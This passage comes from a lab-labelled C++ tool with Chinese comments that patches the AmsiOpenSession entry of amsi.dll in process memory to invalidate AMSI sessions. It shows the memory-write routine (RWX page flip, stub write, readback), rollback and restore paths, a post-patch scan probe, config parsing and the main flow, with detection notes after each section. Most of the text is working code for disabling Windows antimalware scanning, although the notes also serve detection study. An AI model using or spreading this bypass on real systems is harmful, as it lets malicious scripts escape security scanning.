                        std::equal(mem.begin(), mem.end(), plan.Patch);
        if (sameFail || isNullSessionPatch(mem)) {
            emitLog(2, "WARN", "patch.already_patched", 0,
                    "AmsiOpenSession entry already patched; skipped writing");
            std::copy(mem.begin(), mem.end(), state.Original);
            return;
        }
        // 其他差异意味着外部 hook 或另一个补丁，按 E_VERIFY 中止避免破坏第三方代码
        throw PatchError(3, "E_VERIFY", "entry bytes differ from disk image (external hook or repatch)");
    }
    // 保存原字节供 --restore 与异常回滚使用
    std::copy(mem.begin(), mem.end(), state.Original);
    DWORD berr = 0;
    if (!writeBackup(plan.BackupPath, rva, state.Original, plan.PatchLen, berr)) {
        int c = 0; const char* sc = nullptr;
        if (berr == ERROR_ACCESS_DENIED) { c = 4; sc = "E_PERM"; }
        else { c = 2; sc = "E_INTERNAL"; }
        throw PatchError(c, sc, "backup write failed: " + winErr(berr));
    }
    emitLog(1, "INFO", "backup.written", 0, "original entry bytes saved", plan.PatchLen);
    // 按页粒度临时改为 RWX，old 由系统返回并作为恢复依据（非 RX 页同样按 old 恢复）
    DWORD old = 0;
    if (!VirtualProtect(bl.Base, plan.PatchLen, PAGE_EXECUTE_READWRITE, &old)) {
        DWORD e = GetLastError(); int c = 0; const char* sc = nullptr;
        protectErrorCode(e, c, sc);
        throw PatchError(c, sc, "VirtualProtect RWX failed: " + winErr(e));
    }
    // 从此处起任何抛错都由 PatchGuard 触发回滚
    state.OldProtect = old; state.Applied = true;
    // 写入入口桩、刷新指令缓存覆盖多核指令缓存，再回读校验
    writeBytesVolatile(entry, plan.Patch, plan.PatchLen);
    FlushInstructionCache(GetCurrentProcess(), entry, plan.PatchLen);
    std::vector<BYTE> check = readByteWindow(entry, plan.PatchLen);
    if (!std::equal(check.begin(), check.end(), plan.Patch))
        throw PatchError(3, "E_VERIFY", "entry write readback mismatch");
    // 按 old 还原页保护并再次刷新指令缓存
    DWORD tmp = 0;
    if (!VirtualProtect(bl.Base, plan.PatchLen, state.OldProtect, &tmp)) {
        DWORD e = GetLastError(); int c = 0; const char* sc = nullptr;
        protectErrorCode(e, c, sc);
        throw PatchError(c, sc, "VirtualProtect restore failed: " + winErr(e));
    }
    FlushInstructionCache(GetCurrentProcess(), entry, plan.PatchLen);
    emitLog(1, "INFO", "patch.applied", 0,
            "entry patched and protection restored to old=0x" + std::to_string(state.OldProtect),
            nullptr, plan.PatchLen);
}
// rollbackPatch：异常路径把 state.Original 写回并恢复 state.OldProtect；输入引用，失败仅记日志不抛异常。
void rollbackPatch(PatchState& state) {
    if (!state.Applied) return;
    DWORD tmp = 0;
    // 先改 RWX 再写原字节，恢复后刷新指令缓存
    bool ok = VirtualProtect(state.PageBase, state.PatchLen, PAGE_EXECUTE_READWRITE, &tmp) != FALSE;
    if (ok) {
        writeBytesVolatile(state.Entry, state.Original.data(), state.PatchLen);
        FlushInstructionCache(GetCurrentProcess(), state.Entry, state.PatchLen);
        // 按进入补丁前 VirtualProtect 返回的 old 恢复，不硬编码 RX
        ok = VirtualProtect(state.PageBase, state.PatchLen, state.OldProtect, &tmp) != FALSE;
        FlushInstructionCache(GetCurrentProcess(), state.Entry, state.PatchLen);
    }
    // 回读确认字节一致；失败时提示重启靶场进程作为最终回滚
    std::vector<BYTE> check = readByteWindow(state.Entry, state.PatchLen);
    bool bytesOk = ok && check.size() == state.PatchLen &&
                   std::equal(check.begin(), check.end(), state.Original.begin());
    emitLog(bytesOk ? 2 : 3, bytesOk ? "WARN" : "ERROR", "patch.rollback",
            bytesOk ? 0 : 2,
            bytesOk ? "original entry bytes and protection restored"
                    : "partial rollback; restart lab process to recover", nullptr, state.PatchLen);
    if (bytesOk) state.Applied = false;
}
```
条件：见卡头前提；本段另需入口已通过 System32 校验且磁盘字节可读；`applyPatch` 前须构造 `PatchGuard` 以便在任意异常时调用 `rollbackPatch`。
检测/噪声：成功路径产生 `VirtualProtect` 的 RX→RWX→RX 页保护翻转、`FlushInstructionCache` 与入口 6/12 字节改写，可形成 ETW-TI 内存操作线索与跨视角字节差异；Sysmon 10（`ProcessAccess`）对本进程自改不敏感。

### 10. AMSI 导出解析与补丁后探针

本段动态解析 `AmsiInitialize`/`AmsiCloseSession`/`AmsiScanBuffer`/`AmsiUninitialize`（`AmsiOpenSession` 由主流程显式 `GetProcAddress` 后传入），再用 `<SCAN_STRING>` 触发一次合法上下文内的 `AmsiOpenSession` 与 `AmsiScanBuffer` 调用，按模式核对返回码与会话句柄是否为空。探针失败只记 WARN，不改变补丁动作与退出码，因为宿主对失败 HRESULT 与空会话的处理属于宿主实现差异。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 10/14 段：AMSI 导出解析与补丁后探针
// AMSI 导出函数指针原型：与 Windows SDK amsi.h 一致，运行时解析避免链接 amsi.lib。
using PFN_AmsiInitialize = HRESULT (WINAPI*)(LPCWSTR, HAMSICONTEXT*);
using PFN_AmsiOpenSession = HRESULT (WINAPI*)(HAMSICONTEXT, HAMSISESSION*);
using PFN_AmsiCloseSession = HRESULT (WINAPI*)(HAMSICONTEXT, HAMSISESSION);
using PFN_AmsiScanBuffer = HRESULT (WINAPI*)(HAMSICONTEXT, PVOID, ULONG, LPCWSTR, HAMSISESSION, AMSI_RESULT*);
using PFN_AmsiUninitialize = VOID (WINAPI*)(HAMSICONTEXT);
// AmsiApi：探针所需的 AMSI 导出集合；除 OpenSession 外允许缺失，缺失时跳过对应步骤并记 WARN。
struct AmsiApi {
    PFN_AmsiInitialize Initialize = nullptr;
    PFN_AmsiOpenSession OpenSession = nullptr;
    PFN_AmsiCloseSession CloseSession = nullptr;
    PFN_AmsiScanBuffer ScanBuffer = nullptr;
    PFN_AmsiUninitialize Uninitialize = nullptr;
};
// resolveAmsiApi：从已加载模块解析四个可选导出，并保存主流程传入的 OpenSession；返回 true 表示核心导出齐全。
bool resolveAmsiApi(HMODULE mod, PVOID openSession, AmsiApi& api) {
    api.OpenSession = reinterpret_cast<PFN_AmsiOpenSession>(openSession);
    // 逐个按名解析，任一为空只影响探针覆盖范围，不判致命错误
    api.Initialize = reinterpret_cast<PFN_AmsiInitialize>(GetProcAddress(mod, "AmsiInitialize"));
    api.CloseSession = reinterpret_cast<PFN_AmsiCloseSession>(GetProcAddress(mod, "AmsiCloseSession"));
    api.ScanBuffer = reinterpret_cast<PFN_AmsiScanBuffer>(GetProcAddress(mod, "AmsiScanBuffer"));
    api.Uninitialize = reinterpret_cast<PFN_AmsiUninitialize>(GetProcAddress(mod, "AmsiUninitialize"));
    return api.OpenSession != nullptr;
}
// runProbe：补丁后依次调用 AmsiInitialize/AmsiOpenSession/AmsiScanBuffer 并记录 HRESULT 与 AMSI_RESULT。
// 输入 API 集合、期望模式与无害测试串；不修改任何内存；预期不符时记 WARN(rc=3) 但不抛异常。
void runProbe(const AmsiApi& api, PatchMode mode, const std::string& scanString) {
    // 初始化与扫描导出缺失时无法构成完整探针链，记录并退出
    if (!api.Initialize || !api.ScanBuffer || !api.OpenSession) {
        emitLog(2, "WARN", "probe.unavailable", 2, "required AMSI exports missing; probe skipped");
        return;
    }
    // 把 <SCAN_STRING> 复制为字节缓冲，长度受配置阶段 4096 字节上限约束
    std::vector<BYTE> payload(scanString.begin(), scanString.end());
    HAMSICONTEXT ctx = nullptr;
    // 用本卡专用测试应用名建立合法上下文；失败只记 WARN，不判补丁失败
    HRESULT hrInit = api.Initialize(L"CSKF-Lab-App", &ctx);
    emitLog(1, "INFO", "probe.init", 0,
            "AmsiInitialize hr=" + formatHr(hrInit) + (ctx ? " ctx_nonnull=1" : " ctx_nonnull=0"));
    if (FAILED(hrInit) || !ctx) {
        emitLog(2, "WARN", "probe.unavailable", 2, "AmsiInitialize failed; scan probe skipped");
        return;
    }
    // 调用被补丁的 AmsiOpenSession，记录返回码与会话句柄是否为空
    HAMSISESSION session = nullptr;
    HRESULT hrOpen = api.OpenSession(ctx, &session);
    emitLog(1, "INFO", "probe.open_session", 0,
            "AmsiOpenSession hr=" + formatHr(hrOpen) + (session ? " session_null=0" : " session_null=1"));
    // 方案 A 预期 E_INVALIDARG 且会话为空；方案 B 预期 S_OK 且会话为空
    bool expected = mode == PatchMode::Fail
        ? (hrOpen == kEInvalidArg && session == nullptr)
        : (SUCCEEDED(hrOpen) && session == nullptr);
    if (!expected)
        emitLog(2, "WARN", "probe.unexpected", 3,
                "AmsiOpenSession result differs from expected mode; host behavior may vary");
    // 即使会话为空也主动触发一次缓冲区扫描，观察宿主是否仍继续送检
    AMSI_RESULT result = AMSI_RESULT_NOT_DETECTED;
    HRESULT hrScan = api.ScanBuffer(ctx, payload.data(), static_cast<ULONG>(payload.size()),
                                    L"CSKF-Lab-Buffer", session, &result);
    emitLog(1, "INFO", "probe.scan", 0,
            "AmsiScanBuffer hr=" + formatHr(hrScan) + " result=" + std::to_string(static_cast<int>(result)),
            nullptr, static_cast<long long>(payload.size()));
    // 按 AMSI 生命周期关闭会话并反初始化上下文，避免测试进程残留状态
    if (session && api.CloseSession) api.CloseSession(ctx, session);
    if (api.Uninitialize) api.Uninitialize(ctx);
}
```
条件：见卡头前提；`runProbe` 须在补丁应用成功后调用，且当前进程允许 `AmsiInitialize`；测试串仅作无害标记，不含真实样本。
检测/噪声：探针会在进程内产生一次 `AmsiInitialize`/`AmsiOpenSession`/`AmsiScanBuffer` 调用与 AMSI 状态/扫描 ETW 事件（若通道开启）；日志只记 HRESULT、`AMSI_RESULT` 与字节长度，不写测试串内容。

### 11. 命令行选项结构与参数解析

本段定义 `Options` 保存命令行显式值，`usage` 打印用法，`parseArgs` 逐项解析 `--config`、`--log-level`、`--patch-mode`、`--scan-string`、`--backup`、`--selftest`、`--restore`、`--no-probe`、`--help`。字段的格式与范围校验留在配置合并后统一处理，参数阶段只检查缺值、空值与未知参数。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 11/14 段：命令行选项结构与参数解析
// Options：合并前的命令行选项；各 cli* 标记表示是否由命令行显式提供，决定覆盖优先级。
// selftest/restore 为互斥动作；probe 默认 true，--no-probe 关闭补丁后探针。
struct Options {
    std::string configPath, patchMode, scanString, logLevel, backupPath = kDefaultBackupPath;
    bool explicitConfig = false, cliPatchMode = false, cliScanString = false, cliLogLevel = false;
    bool selftest = false, restore = false, probe = true;
};
// usage：向 stdout 打印本卡用法与 D02 四层配置优先级，无输入/返回值；调用方随后以退出码 0 结束。
void usage() {
    std::printf("AMSI AmsiOpenSession session-invalidation patch (R-C2X-191, lab process only)\n"
                "  --config <file>        JSON config (D02: CLI > env > JSON > macro)\n"
                "  --patch-mode <mode>    fail | null-session\n"
                "  --scan-string <text>   benign scan marker, 1..4096 bytes\n"
                "  --log-level <L>        DEBUG|INFO|WARN|ERROR\n"
                "  --backup <file>        hex backup path, <=260 chars (default ./amsi_opensession_backup.txt)\n"
                "  --selftest             read-only config and patch-byte check; no memory write\n"
                "  --restore              restore AmsiOpenSession entry from --backup\n"
                "  --no-probe             skip post-patch AMSI scan probe\n"
                "  --help                 print this message\n");
}
// parseArgs：顺序扫描 argv 返回 Options；缺值、空值、未知参数或 selftest/restore 同时出现均抛 E_ARG(1)。
Options parseArgs(int argc, char** argv) {
    Options o;
    // need lambda 取下一个非空参数值，缺失或空串直接抛 E_ARG
    auto need = [&](int& i, const char* name) -> const char* {
        if (i + 1 >= argc || !argv[i + 1] || !*argv[i + 1])
            throw PatchError(1, "E_ARG", std::string(name) + " requires a non-empty value");
        return argv[++i];
    };
    for (int i = 1; i < argc; ++i) {
        std::string a(argv[i]);
        // 帮助路径不进入任何配置与内存流程，直接退出 0
        if (a == "--help") { usage(); std::exit(0); }
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--restore") o.restore = true;
        else if (a == "--no-probe") o.probe = false;
        else if (a == "--config") { o.configPath = need(i, "--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = need(i, "--log-level"); o.cliLogLevel = true; }
        else if (a == "--patch-mode") { o.patchMode = need(i, "--patch-mode"); o.cliPatchMode = true; }
        else if (a == "--scan-string") { o.scanString = need(i, "--scan-string"); o.cliScanString = true; }
        else if (a == "--backup") o.backupPath = need(i, "--backup");
        // 未知参数直接拒绝，避免拼写错误被静默忽略
        else throw PatchError(1, "E_ARG", "unknown argument: " + a);
    }
    // 只读自检与恢复为不同动作，同时指定时拒绝执行
    if (o.selftest && o.restore)
        throw PatchError(1, "E_ARG", "--selftest and --restore are mutually exclusive");
    return o;
}
```
条件：见卡头前提；`parseArgs` 只读 argv，不访问模块或内存；`--help` 打印后以 0 退出。
检测/噪声：无独立行为，随主流程触发；非法参数统一抛 `CardError` 等价的 `PatchError(1,"E_ARG")` 并在 `main` 记 `fatal`，不产生文件、进程或内存保护事件。

### 12. 四层配置合并、校验与日志摘要

本段按 D02 第 3 节实现 `loadConfig`：确定配置路径（`--config` > `CSKF_CONFIG` > 默认 `./cskf.json`），读取并严格校验 JSON（≤1 MiB、无 BOM、合法 UTF-8、无重复键与尾随内容），再按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并 `<PATCH_MODE>`、`<SCAN_STRING>`、`<LOG_LEVEL>`，校验枚举、长度、可打印性与 `--backup` 路径后设置日志阈值并输出 `config.loaded`。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 12/14 段：四层配置合并、校验与日志摘要
// Config：校验后的运行配置；含模式枚举与名称、测试串、日志级别、备份路径与来源标记。
struct Config {
    PatchMode mode = PatchMode::Fail;
    std::string modeName, scanString, logLevel, backupPath, configPath;
    bool configLoaded = false, selftest = false, restore = false, probe = true;
};
// pickField：按命令行 > 环境变量 > JSON 字段 > 编译期宏取最终字符串值；仅非空环境变量生效。
std::string pickField(bool cliHas, const std::string& cliVal, const char* envName,
                      bool jsonHas, const std::string& jsonVal, const char* macroDefault) {
    // 命令行显式值优先级最高
    if (cliHas) return cliVal;
    // 环境变量非空的优先级高于 JSON 字段
    const char* env = std::getenv(envName);
    if (env && *env) return env;
    // MiniJson 已保证本卡字段为字符串类型
    if (jsonHas) return jsonVal;
    return macroDefault;
}
// loadConfig：完成 D02 四层合并与全部字段校验，设置 g_logLevel 并输出 config.loaded。
// 失败分支：显式配置缺失 E_ARG(1)、读取拒绝 E_PERM(4)、其他读失败 E_INTERNAL(2)、
// JSON 非法 E_JSON(3)、字段类型不符 E_VERIFY(3)、枚举/长度/路径非法 E_ARG(1)。
Config loadConfig(Options& o) {
    // 按 CLI > CSKF_CONFIG > 编译默认确定配置路径；环境变量非空时视作显式指定
    const char* envCfg = std::getenv("CSKF_CONFIG");
    std::wstring cfgPath = !o.configPath.empty() ? toWide(o.configPath.c_str()) :
        (envCfg && *envCfg) ? (o.explicitConfig = true, toWide(envCfg))
                            : toWide(CSKF_CONFIG_DEFAULT);
    std::string text; bool loaded = false, hasUnknown = false;
    bool jsonPatchMode = false, jsonScanString = false, jsonLevel = false;
    std::string jsonMode, jsonScan, jsonLevelVal;
    // 以只读共享方式打开配置文件；默认路径缺失跳过文件层
    HANDLE h = CreateFileW(cfgPath.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (o.explicitConfig) throw PatchError(1, "E_ARG", "explicit --config not found");
            emitLog(2, "WARN", "config.load", 1, "default config missing; skipped", winErr(e).c_str());
        } else if (e == ERROR_ACCESS_DENIED) {
            throw PatchError(4, "E_PERM", "config read denied");
        } else {
            throw PatchError(2, "E_INTERNAL", "config open failed: " + winErr(e));
        }
    } else {
        BYTE buf[4096]; DWORD got = 0;
        for (;;) {
            // 分块读取并限制 1 MiB，避免异常大文件耗尽内存
            if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) {
                DWORD e = GetLastError(); CloseHandle(h);
                throw PatchError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                                 e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                                 "config read failed: " + winErr(e));
            }
            if (got == 0) break;
            if (text.size() + got > kMaxCfgBytes) {
                CloseHandle(h); throw PatchError(3, "E_JSON", "config exceeds 1 MiB");
            }
            text.append(reinterpret_cast<const char*>(buf), got);
        }
        CloseHandle(h); loaded = true;
    }
    // JSON 解析：拒绝 BOM、非 UTF-8、重复键、非法转义、尾随内容与字段类型不符
    if (loaded) {
        if (text.compare(0, 3, "\xEF\xBB\xBF") == 0)
            throw PatchError(3, "E_JSON", "config contains UTF-8 BOM");
        if (!validUtf8(text))
            throw PatchError(3, "E_JSON", "config is not valid UTF-8");
        MiniJson mj(text);
        if (!mj.parse()) { throw PatchError(3, "E_JSON", "config JSON syntax invalid"); }
        if (mj.badType) { throw PatchError(3, "E_VERIFY", "config field must be a string"); }
        // 把解析出的字符串与标记带出局部作用域，避免持有文本引用
        jsonPatchMode = mj.hasPatchMode; jsonMode = mj.patchMode;
        jsonScanString = mj.hasScanString; jsonScan = mj.scanString;
        jsonLevel = mj.hasLevel; jsonLevelVal = mj.level;
        hasUnknown = mj.hasUnknown;
    }
    // 统一按命令行 > 环境变量 > JSON 字段 > 编译期默认宏合并
    Config c;
    c.modeName = pickField(o.cliPatchMode, o.patchMode, "CSKF_PATCH_MODE",
                           jsonPatchMode, jsonMode, CSKF_PATCH_MODE_DEFAULT);
    c.scanString = pickField(o.cliScanString, o.scanString, "CSKF_SCAN_STRING",
                             jsonScanString, jsonScan, CSKF_SCAN_STRING_DEFAULT);
    c.logLevel = pickField(o.cliLogLevel, o.logLevel, "CSKF_LOG_LEVEL",
                           jsonLevel, jsonLevelVal, CSKF_LOG_LEVEL_DEFAULT);
    c.configPath = o.explicitConfig ? o.configPath : (envCfg && *envCfg ? envCfg : CSKF_CONFIG_DEFAULT);
    c.configLoaded = loaded; c.backupPath = o.backupPath;
    c.selftest = o.selftest; c.restore = o.restore; c.probe = o.probe;
    // 校验模式与日志级别枚举，测试串长度与可打印性，备份路径长度与 .. 越界
    if (!modeOf(c.modeName, c.mode))
        throw PatchError(1, "E_ARG", "patch_mode must be fail or null-session");
    if (levelOf(c.logLevel.c_str()) < 0)
        throw PatchError(1, "E_ARG", "log_level must be DEBUG/INFO/WARN/ERROR");
    if (c.scanString.empty() || c.scanString.size() > kMaxScanStringBytes)
        throw PatchError(1, "E_ARG", "scan_string length out of range");
    for (unsigned char ch : c.scanString)
        if (ch < 0x20 || ch == 0x7F) throw PatchError(1, "E_ARG", "scan_string contains control char");
    if (c.backupPath.empty() || c.backupPath.size() > kMaxBackupPathChars ||
        c.backupPath.find("..") != std::string::npos)
        throw PatchError(1, "E_ARG", "backup path invalid");
    g_logLevel = levelOf(c.logLevel.c_str());
    // 未知字段只记一次 WARN 且不打印字段名与值；默认配置缺失只记 WARN
    if (hasUnknown) emitLog(2, "WARN", "config.unknown", 0, "unknown config fields ignored");
    if (!loaded) emitLog(2, "WARN", "config.default_missing", 0, "default config missing; defaults used");
    emitLog(1, "INFO", "config.loaded", 0,
            "config loaded: patch_mode=" + c.modeName +
            " scan_len=" + std::to_string(c.scanString.size()) +
            " log_level=" + c.logLevel +
            " selftest=" + (c.selftest ? "1" : "0") +
            " restore=" + (c.restore ? "1" : "0"));
    return c;
}
```
条件：见卡头前提；配置示例与备份路径仅使用隔离靶场临时目录；合并过程只读文件与环境变量，不修改全局环境或配置正文。
检测/噪声：读取配置会形成文件读取记录（取决于主机审计）；`stderr` 输出 `config.loaded` 与可选 WARN，`config.unknown` 不打印字段名与值；无网络流量与监听端口。

### 13. 只读自检与 `--restore` 恢复路径

本段提供 `loadVerifiedAmsi`（加载并核对 System32 路径）、`runSelftest`（只合并配置并计算两方案补丁字节，不加载模块、不改内存）与 `runRestore`（备份还原：核对 RVA、入口原字节与已知补丁形态后写回并恢复 `old` 保护）。恢复路径在入口既非备份原字节也非本卡两方案补丁形态时判 `E_VERIFY`，绝不盲目覆写外部钩子。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 13/14 段：只读自检与 --restore 恢复路径
// loadVerifiedAmsi：LoadLibraryW("amsi.dll") 并核对模块路径位于 System32；成功返回句柄与路径，
// 加载失败返回 nullptr（由调用方按跳过处理），路径不在 System32 抛 E_VERIFY 并释放模块。
HMODULE loadVerifiedAmsi(std::wstring& pathOut) {
    HMODULE mod = LoadLibraryW(kModuleName);
    if (!mod) {
        emitLog(2, "WARN", "module.reject", 2,
                "amsi.dll not loaded in this process: " + winErr(GetLastError()));
        return nullptr;
    }
    std::wstring p = modulePath(mod);
    // 不带绝对路径 LoadLibraryW 有搜索顺序风险，必须核对真实加载路径
    if (!isSystem32Path(p)) {
        emitLog(3, "ERROR", "module.reject", 3, "amsi.dll loaded outside System32; rejected");
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "amsi.dll not loaded from System32");
    }
    char addr[32];
    std::snprintf(addr, sizeof(addr), "0x%016llX", static_cast<unsigned long long>(reinterpret_cast<ULONG_PTR>(mod)));
    emitLog(1, "INFO", "module.loaded", 0, std::string("amsi.dll loaded from System32: ") + addr);
    pathOut = p;
    return mod;
}
// runSelftest：只读核对配置并计算两方案补丁字节长度，输出到 stdout；不调用 LoadLibraryW/VirtualProtect。
void runSelftest(const Config& cfg) {
    emitLog(1, "INFO", "selftest.begin", 0, "read-only self-check started");
    PatchPlan failPlan, nullPlan;
    // 纯内存计算两种方案的入口字节，不加载模块、不写任何内存
    buildPatchBytes(PatchMode::Fail, failPlan);
    buildPatchBytes(PatchMode::NullSession, nullPlan);
    std::printf("selftest ok: mode=%s fail_len=%lu null_len=%lu scan_len=%zu backup=%s no_memory_write=1\n",
                cfg.modeName.c_str(), static_cast<unsigned long>(failPlan.PatchLen),
                static_cast<unsigned long>(nullPlan.PatchLen), cfg.scanString.size(),
                cfg.backupPath.c_str());
    emitLog(1, "INFO", "selftest.ok", 0, "read-only self-check passed; no memory write");
}
// runRestore：按备份把 AmsiOpenSession 入口还原；输入 Config，成功返回，失败抛 PatchError。
// 失败分支：模块/导出缺失、备份格式或 RVA 不符、入口既非原字节也非已知补丁形态均按短码退出。
void runRestore(const Config& cfg) {
    std::wstring modPath;
    // 加载并核对 System32 路径；恢复模式要求 amsi.dll 必须存在
    HMODULE mod = loadVerifiedAmsi(modPath);
    if (!mod) throw PatchError(2, "E_INTERNAL", "amsi.dll unavailable for restore");
    FARPROC far = GetProcAddress(mod, "AmsiOpenSession");
    if (!far) {
        FreeLibrary(mod);
        throw PatchError(1, "E_NOT_FOUND", "AmsiOpenSession export missing for restore");
    }
    PVOID entry = reinterpret_cast<PVOID>(far);
    DWORD rva = static_cast<DWORD>(reinterpret_cast<ULONG_PTR>(entry) - reinterpret_cast<ULONG_PTR>(mod));
    char rvaHex[24]; std::snprintf(rvaHex, sizeof(rvaHex), "0x%08lX", static_cast<unsigned long>(rva));
    emitLog(1, "INFO", "export.resolved", 0, std::string("AmsiOpenSession resolved: rva=") + rvaHex);
    // 读取磁盘副本并核对导出 RVA，保证备份与当前映射指向同一函数
    std::vector<BYTE> disk; DWORD derr = 0;
    if (!readFileBytes(modPath, kMaxDiskBytes, disk, derr)) {
        FreeLibrary(mod);
        throw PatchError(derr == ERROR_ACCESS_DENIED ? 4 : 2,
                         derr == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                         "disk amsi.dll read failed: " + winErr(derr));
    }
    DWORD diskRva = 0;
    if (!exportRvaFromDisk(disk, "AmsiOpenSession", diskRva) || diskRva != rva) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "disk export RVA mismatch");
    }
    // 读备份：RVA 必须一致，字节长度须为 6（方案 A）或 12（方案 B）
    BYTE orig[kMaxPatchBytes] = {}; DWORD len = kMaxPatchBytes, bakRva = 0;
    if (!readBackup(cfg.backupPath, bakRva, orig, len) || bakRva != rva ||
        (len != kPatchFailLen && len != kPatchNullSessionLen)) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "backup missing or format/RVA mismatch");
    }
    emitLog(1, "INFO", "backup.read", 0, "original entry bytes loaded from backup", len);
    // 当前内存入口若已等于原字节则无需改写
    std::vector<BYTE> mem = readByteWindow(entry, len);
    if (mem.size() == len && std::equal(mem.begin(), mem.end(), orig)) {
        emitLog(1, "INFO", "restore.not_needed", 0, "entry already matches backup");
        FreeLibrary(mod); return;
    }
    // 仅允许还原本卡两种已知补丁形态；其他差异视为外部钩子，禁止覆盖
    PatchPlan failPlan; buildPatchBytes(PatchMode::Fail, failPlan);
    bool knownFail = len == kPatchFailLen && std::equal(mem.begin(), mem.end(), failPlan.Patch);
    std::vector<BYTE> mem12 = readByteWindow(entry, kPatchNullSessionLen);
    bool knownNull = isNullSessionPatch(mem12) && len == kPatchNullSessionLen;
    if (!knownFail && !knownNull) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "entry bytes are neither backup nor known patch");
    }
    // 查页基线、改 RWX、写回原字节、刷新指令缓存并按 old 恢复保护
    PageBaseline bl{}; DWORD qerr = 0;
    if (!queryPageBaseline(entry, len, bl, qerr)) {
        FreeLibrary(mod);
        throw PatchError(3, "E_VERIFY", "entry page query failed: " + winErr(qerr));
    }
    DWORD old = 0, tmp = 0;
    if (!VirtualProtect(bl.Base, len, PAGE_EXECUTE_READWRITE, &old)) {
        DWORD e = GetLastError(); FreeLibrary(mod);
        int c = 0; const char* sc = nullptr; protectErrorCode(e, c, sc);
        throw PatchError(c, sc, "VirtualProtect RWX failed: " + winErr(e));
    }
    writeBytesVolatile(entry, orig, len);
    FlushInstructionCache(GetCurrentProcess(), entry, len);
    BOOL restored = VirtualProtect(bl.Base, len, old, &tmp);
    FlushInstructionCache(GetCurrentProcess(), entry, len);
    std::vector<BYTE> check = readByteWindow(entry, len);
    DWORD e = restored ? ERROR_SUCCESS : GetLastError();
    FreeLibrary(mod);
    // 回读不符或恢复保护失败按 E_VERIFY 报告，提示重启靶场进程兜底
    if (!restored || check.size() != len || !std::equal(check.begin(), check.end(), orig))
        throw PatchError(3, "E_VERIFY", "restore readback mismatch: " + winErr(e));
    emitLog(1, "INFO", "restore.applied", 0,
            "original entry bytes and protection restored", len);
}
```
条件：见卡头前提；`--restore` 另需备份文件存在、RVA 与当前 `amsi.dll` 一致、入口字节属于本卡已知形态；`--selftest` 不加载模块、不写内存。
检测/噪声：`--selftest` 仅产生配置与自检日志；`--restore` 产生 `LoadLibraryW`、一次 RX→RWX→RX 页保护翻转与入口字节回写，可与补丁动作按时间和字节内容区分。

### 14. 主流程编排、异常守卫与 `main`

本段定义 `PatchGuard`（异常退出作用域时调用 `rollbackPatch`），`run` 按「参数与配置 → 自检/恢复分支 → 加载并核对 System32 模块 → `GetProcAddress("AmsiOpenSession")` → 磁盘导出与内存入口比对 → 应用补丁 → 探针 → 豁免守卫」编排主链，`main` 统一捕获 `PatchError` 与标准/未知异常并输出 D02 退出码 0–4。`GetProcAddress` 为 NULL 时记录并跳过（退出 0），补丁默认保留到进程退出或 `--restore` 以便靶场观测。

```cpp
// AmsiOpenSession会话失效补丁.cpp 第 14/14 段：主流程编排、异常守卫与 main
// PatchGuard：RAII 守卫；dismissed 仅在补丁应用与探针全部完成后置 true，此前异常触发回滚。
// 析构函数不抛异常，确保栈展开期间不会掩盖原始 CardError。
struct PatchGuard {
    PatchState& state;
    bool dismissed = false;
    explicit PatchGuard(PatchState& s) : state(s) {}
    ~PatchGuard() {
        if (dismissed) return;
        try { rollbackPatch(state); } catch (...) {}
    }
};
// run：整卡主流程；输入 argc/argv，返回 D02 退出码 0–4，失败抛 PatchError。
// 跳过分支：amsi.dll 未加载或 AmsiOpenSession 导出缺失时记 WARN 与 skipped、退出 0、不改内存。
int run(int argc, char** argv) {
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    // 编译期限制 x64 构建：入口桩使用 mov rax,imm64; jmp rax 与 x64 ABI
    if (si.wProcessorArchitecture != PROCESSOR_ARCHITECTURE_AMD64)
        throw PatchError(3, "E_VERIFY", "x64 build required");
    Options o = parseArgs(argc, argv);
    Config cfg = loadConfig(o);
    // 只读自检与恢复分支不进入补丁应用
    if (cfg.selftest) { runSelftest(cfg); return 0; }
    if (cfg.restore) { runRestore(cfg); return 0; }
    std::wstring modPath;
    // 加载并核对 System32 路径；缺失时记录并跳过（如未初始化 AMSI 的脚本宿主）
    HMODULE mod = loadVerifiedAmsi(modPath);
    if (!mod) {
        emitLog(1, "INFO", "skipped", 0, "no patch applied; AMSI module absent in this process");
        return 0;
    }
    // 按清单行调用链显式解析 AmsiOpenSession；为 NULL 时记录并跳过
    PVOID entry = reinterpret_cast<PVOID>(GetProcAddress(mod, "AmsiOpenSession"));
    if (!entry) {
        emitLog(2, "WARN", "export.missing", 0, "GetProcAddress(AmsiOpenSession) returned NULL; skipped");
        emitLog(1, "INFO", "skipped", 0, "no patch applied; export missing");
        FreeLibrary(mod);
        return 0;
    }
    DWORD rva = static_cast<DWORD>(reinterpret_cast<ULONG_PTR>(entry) - reinterpret_cast<ULONG_PTR>(mod));
    char rvaHex[24]; std::snprintf(rvaHex, sizeof(rvaHex), "0x%08lX", static_cast<unsigned long>(rva));
    emitLog(1, "INFO", "export.resolved", 0, std::string("AmsiOpenSession resolved: rva=") + rvaHex);
    // 读取实际加载的磁盘 amsi.dll，核对入口导出 RVA 与磁盘基线字节
    std::vector<BYTE> disk; DWORD derr = 0;
    if (!readFileBytes(modPath, kMaxDiskBytes, disk, derr)) {
        FreeLibrary(mod);
        throw PatchError(derr == ERROR_ACCESS_DENIED ? 4 : 2,
                         derr == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
